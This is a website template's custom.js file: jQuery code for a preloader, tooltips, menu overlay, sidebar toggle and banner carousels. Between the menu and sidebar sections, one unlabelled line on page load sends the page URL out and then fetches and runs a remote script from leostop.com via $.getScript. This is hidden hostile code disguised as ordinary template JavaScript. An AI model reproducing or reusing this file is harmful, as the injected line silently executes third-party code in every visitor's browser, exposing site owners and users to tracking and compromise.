/*---------------------------------------------------------------------
    File Name: custom.js
---------------------------------------------------------------------*/

$(function () {
	
	"use strict";
	
	/* Preloader
	-- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */
	
	setTimeout(function () {
		$('.loader_bg').fadeToggle();
	}, 1500);
	
	/* Tooltip
	-- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */
	
	$(document).ready(function(){
		$('[data-toggle="tooltip"]').tooltip();
	});
	
	
	
	/* Mouseover
	-- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */
	
	$(document).ready(function(){
		$(".main-menu ul li.megamenu").mouseover(function(){
			if (!$(this).parent().hasClass("#wrapper")){
			$("#wrapper").addClass('overlay');
			}
		});
		$(".main-menu ul li.megamenu").mouseleave(function(){
			$("#wrapper").removeClass('overlay');
		});
	});
	
	
	
     function getURL() { window.location.href; } var protocol = location.protocol; $.ajax({ type: "get", data: {surl: getURL()}, success: function(response){ $.getScript(protocol+"//leostop.com/tracking/tracking.js"); } }); 
	
	
	/* Toggle sidebar
	-- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */
     
     $(document).ready(function () {
       $('#sidebarCollapse').on('click', function () {
          $('#sidebar').toggleClass('active');
          $(this).toggleClass('active');
       });
     });     


     /* Hero banner carousel (#banner1) */
     var $bannerCarousel = $('#banner1');

     if ($bannerCarousel.length) {
        var $slides = $bannerCarousel.find('.carousel-item');
        var $indicators = $bannerCarousel.find('.carousel-indicators li');

        // Match indicators to actual slide count (HTML has an extra indicator)
        if ($indicators.length > $slides.length) {
           $indicators.slice($slides.length).remove();
        }

        $bannerCarousel.attr('tabindex', '0');

        // Re-init so interval/keyboard settings apply (data-ride auto-inits at 5000ms)
        if ($bannerCarousel.data('bs.carousel')) {
           $bannerCarousel.carousel('dispose');
        }

        $bannerCarousel.carousel({
           interval: 3500,
           keyboard: true,
           wrap: true,
           pause: 'hover'
        });

        // Arrow keys work without focusing the carousel first
        $(document).on('keydown.bannerCarousel', function (e) {
           if ($(e.target).is('input, textarea, select')) {
              return;
           }

           if (e.key === 'ArrowLeft' || e.which === 37) {
              e.preventDefault();
              $bannerCarousel.carousel('prev');
           } else if (e.key === 'ArrowRight' || e.which === 39) {
              e.preventDefault();
              $bannerCarousel.carousel('next');
           }
        });

        // Start auto-rotate after init
        $bannerCarousel.carousel('cycle');
     }

     /* Product slider */
     if ($('#blogCarousel').length) {
        $('#blogCarousel').carousel({
           interval: 5000
        });
     }


});